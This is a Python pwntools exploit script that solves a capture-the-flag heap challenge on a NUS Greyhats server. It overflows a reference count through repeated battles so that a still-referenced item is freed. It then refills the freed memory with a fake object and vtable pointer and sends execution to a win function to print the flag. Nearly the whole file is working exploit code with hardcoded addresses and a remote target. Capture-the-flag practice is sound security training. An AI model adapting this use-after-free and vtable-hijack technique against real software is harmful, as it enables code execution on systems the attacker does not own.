#!/usr/bin/env python3
import argparse
import os
import re
import struct
import sys
import time

from pwn import context, process, remote

HOST = "challs.nusgreyhats.org"
PORT = 31067

ITEMS_VEC = 0x340E2D0
ITEM_VPTR = 0x4095E8
NOTIFICATIONS = 0x40E2C0
WIN = 0x402476
WS = set(b" \t\n\r\v\f")


def p64(x):
    return struct.pack("<Q", x)


def u64(x):
    return struct.unpack("<Q", x.ljust(8, b"\0"))[0]


def oracle(round_no):
    return (round_no * round_no + round_no + 1) % 3


def has_ws(buf):
    return any(c in WS for c in buf)


def send_name(io, idx, payload):
    if has_ws(payload):
        bad = [(i, payload[i]) for i in range(len(payload)) if payload[i] in WS]
        raise ValueError(f"payload contains formatted-input whitespace bytes: {bad[:8]}")
    io.sendline(b"rename %d " % idx + payload)
    io.recvuntil(b"Renamed.\n", timeout=10)
    io.recvuntil(b"blacksmith> ", timeout=10)


def seeded_fake(notifications, total=255):
    payload = bytearray(b"A" * total)
    payload[16:24] = p64(notifications)
    payload[24:32] = p64(notifications + 0x10)
    payload[32:40] = p64(0)
    payload[40:48] = p64(0x100)
    return bytes(payload)


def fake_vptr_to_notifications(notifications):
    payload = bytearray(b"B" * 71)
    payload[16:24] = p64(notifications)
    return bytes(payload)


def start(args):
    if args.local:
        cwd = args.cwd or os.path.dirname(os.path.abspath(args.local)) or None
        io = process([os.path.abspath(args.local)], cwd=cwd)
    else:
        token = args.token or os.environ.get("TEAM_TOKEN")
        if not args.no_token and not token:
            raise SystemExit("set TEAM_TOKEN for remote")
        io = remote(args.host, args.port)
        if not args.no_token:
            io.sendline(token.encode())
    io.recvuntil(b"> ", timeout=20)
    return io


def enter_blacksmith(io):
    io.sendline(b"blacksmith")
    io.recvuntil(b"blacksmith> ", timeout=10)


def leave_blacksmith(io):
    io.sendline(b"back")
    io.recvuntil(b"> ", timeout=10)


def buy(io, item_id):
    io.sendline(b"buy %d" % item_id)
    io.recvuntil(b"Bought ", timeout=10)
    data = io.recvuntil(b".\n", timeout=10)[:-2]
    io.recvuntil(b"blacksmith> ", timeout=10)
    return data


def setup_inventory(io):
    enter_blacksmith(io)
    buy(io, 0)
    buy(io, 1)
    leave_blacksmith(io)


def battle_power(io, power):
    reward = 1 << power
    io.sendline(b"battle")
    for r in range(power + 1):
        io.recvuntil(f"Round {r}> ".encode(), timeout=20)
        io.sendline(str(oracle(r)).encode())
        io.recvuntil(b"Double up? ", timeout=20)
        io.sendline(b"no" if r == power else b"yes")
    t0 = time.time()
    io.recvuntil(f"Rewards queued: {reward}\n".encode(), timeout=1900)
    io.recvuntil(b"> ", timeout=20)
    dt = time.time() - t0
    print(f"[+] queued 2^{power} rewards in {dt:.1f}s", file=sys.stderr)


def wrap_and_free(io):
    # Potion strong count is 2 after `buy 1`. Queue 2^31+...+2^2 first,
    # leaving count 0xfffffffe; the final 2^1 battle then makes the local
    # reward destructor observe count 1 and free the still-referenced chunk.
    for power in list(range(31, 1, -1)) + [1]:
        battle_power(io, power)


def exploit(args):
    notifications = int(args.notifications, 0)
    win = int(args.win, 0)
    io = start(args)
    setup_inventory(io)
    if args.skip_wrap:
        io.sendline(b"forcefree")
        io.recvuntil(b"> ", timeout=10)
    else:
        wrap_and_free(io)

    enter_blacksmith(io)
    # The long input string grows through a 0x50 allocation, consuming the
    # freed Potion chunk as a transient buffer. When it grows again, that chunk
    # is freed back to tcache but still contains the first bytes of our input:
    # a fake Item plus a fake std::string for the next stale rename.
    send_name(io, 0, seeded_fake(notifications))
    send_name(io, 1, p64(win))
    io.sendline(b"inspect 1")

    out = io.recvall(timeout=20)
    sys.stdout.buffer.write(out)
    m = re.search(rb"grey\{[^}\n]*\}", out)
    if not m:
        raise SystemExit("flag not found in output")
    flag = m.group(0).decode()
    print(f"\nFLAG={flag}")
    if args.nonce:
        print(f"VERIFY-{args.nonce}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    ap.add_argument("--token", default="")
    ap.add_argument("--no-token", action="store_true", help="connect to a local TCP service without the team-token gate")
    ap.add_argument("--local", help="local binary path")
    ap.add_argument("--cwd", help="working directory for --local; defaults to the binary directory")
    ap.add_argument("--skip-wrap", action="store_true")
    ap.add_argument("--notifications", default=hex(NOTIFICATIONS))
    ap.add_argument("--win", default=hex(WIN))
    ap.add_argument("--nonce", default=os.environ.get("VERIFY_NONCE", ""))
    ap.add_argument("--log", default="info")
    args = ap.parse_args()
    context.log_level = args.log
    exploit(args)


if __name__ == "__main__":
    main()
